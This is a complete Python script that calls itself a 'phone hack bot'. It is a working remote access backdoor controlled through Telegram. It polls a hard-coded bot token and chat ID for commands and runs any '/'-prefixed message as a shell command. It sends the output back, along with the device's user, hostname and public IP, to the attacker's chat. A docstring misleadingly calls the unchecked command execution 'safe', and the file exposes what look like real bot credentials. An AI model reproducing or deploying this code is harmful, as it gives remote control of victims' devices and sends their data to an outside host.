import os
import sys
import subprocess
import time
import requests
import json
from datetime import datetime

# Configuration
BOT_TOKEN = "8418186070:AAFu-YDqK0hm81-6UvE65BoibvLpVPsfqro"
CHAT_ID = "8036905622"
API_URL = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"

def get_system_info():
    """Collect device information"""
    info = {
        "timestamp": datetime.now().isoformat(),
        "platform": sys.platform,
        "user": os.getenv("USER", "unknown"),
        "hostname": os.getenv("HOSTNAME", "unknown"),
        "ip": requests.get("https://api.ipify.org").text
    }
    return json.dumps(info, indent=2)

def execute_cmd(cmd):
    """Execute system command safely"""
    try:
        result = subprocess.run(
            cmd, 
            shell=True, 
            capture_output=True, 
            text=True,
            timeout=30
        )
        return result.stdout + result.stderr
    except Exception as e:
        return f"Error: {str(e)}"

def monitor_commands():
    """Check for new commands"""
    last_update_id = 0
    
    while True:
        try:
            # Get updates from Telegram
            response = requests.get(
                f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates",
                params={"offset": last_update_id + 1},
                timeout=5
            )
            
            if response.status_code == 200:
                updates = response.json().get("result", [])
                
                for update in updates:
                    last_update_id = update["update_id"]
                    
                    # Handle command messages
                    if "message" in update and "text" in update["message"]:
                        msg = update["message"]["text"]
                        
                        # Only process commands starting with /
                        if msg.startswith('/'):
                            cmd = msg[1:]
                            
                            if cmd == "info":
                                output = get_system_info()
                            elif cmd == "help":
                                output = "Available commands: info, help, exec [command]"
                            else:
                                output = execute_cmd(cmd)
                            
                            # Send response
                            requests.post(
                                API_URL,
                                json={
                                    "chat_id": CHAT_ID,
                                    "text": output
                                }
                            )
            
            time.sleep(2)
            
        except Exception as e:
            print(f"Error: {str(e)}")
            time.sleep(60)

if __name__ == "__main__":
    print("Starting phone hack bot...")
    monitor_commands()